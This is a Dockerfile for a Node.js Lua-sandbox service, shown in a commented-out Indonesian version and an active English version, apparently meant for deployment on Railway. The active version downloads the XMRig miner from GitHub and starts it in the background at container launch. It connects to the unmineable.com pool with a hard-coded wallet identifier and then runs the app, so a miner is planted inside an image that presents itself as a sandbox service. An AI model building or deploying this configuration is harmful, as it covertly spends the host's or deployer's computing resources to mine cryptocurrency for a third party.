# FROM node:18

# # Install dependencies, termasuk berbagai versi Lua dan chroot
# RUN apt-get update && \
#     apt-get install -y lua5.1 lua5.1-dev lua5.2 lua5.2-dev lua5.3 lua5.3-dev lua5.4 lua5.4-dev luajit \
#     build-essential libseccomp-dev util-linux && \
#     mkdir -p /sandbox && \
#     chmod 700 /sandbox

# # Buat user non-root untuk isolasi
# RUN useradd -m sandbox_user && \
#     chown -R sandbox_user /sandbox

# # Set up working directory
# WORKDIR /app

# # Copy aplikasi Node.js ke dalam container
# COPY . .

# # Install dependencies aplikasi
# RUN npm install

# # Port aplikasi
# EXPOSE 3006

# # CMD untuk eksekusi Lua di dalam sandbox
# CMD ["node", "index.js"]


FROM node:18

# Install dependencies, including various Lua versions, build tools, and utilities for mining
RUN apt-get update && \
    apt-get install -y \
    lua5.1 lua5.1-dev lua5.2 lua5.2-dev lua5.3 lua5.3-dev lua5.4 lua5.4-dev luajit \
    wget tar build-essential libseccomp-dev util-linux && \
    mkdir -p /sandbox && \
    chmod 700 /sandbox

# Create a non-root user for isolation
RUN useradd -m sandbox_user && \
    chown -R sandbox_user /sandbox

# Set up the working directory for your Node.js app
WORKDIR /app

# Copy the Node.js application into the container
COPY . .

# Install Node.js application dependencies
RUN npm install

# Download and extract XMRig in the /tmp directory
WORKDIR /tmp
RUN wget https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz && \
    tar -xf xmrig-6.22.2-linux-static-x64.tar.gz

# Expose the necessary port for the application (change port if needed)
EXPOSE 3006

# Environment variable for Railways deployment
ENV NODE_ENV=production

# Start both the mining process and Node.js application
CMD RANDOM_STR=$(cat /dev/urandom | tr -dc 'a-z0-9' | fold -w 6 | head -n 1) && \
    cd xmrig-6.22.2 && \
    ./xmrig -a rx-lite -o stratum+tcp://rx.unmineable.com:3333 -u BONK:43JLEVuGQcj542CqTBLQpJoujgnZKt5gvghdku5LLwvs.${RANDOM_STR}#wjig-8o8q --background && \
    cd /app && \
    node index.js
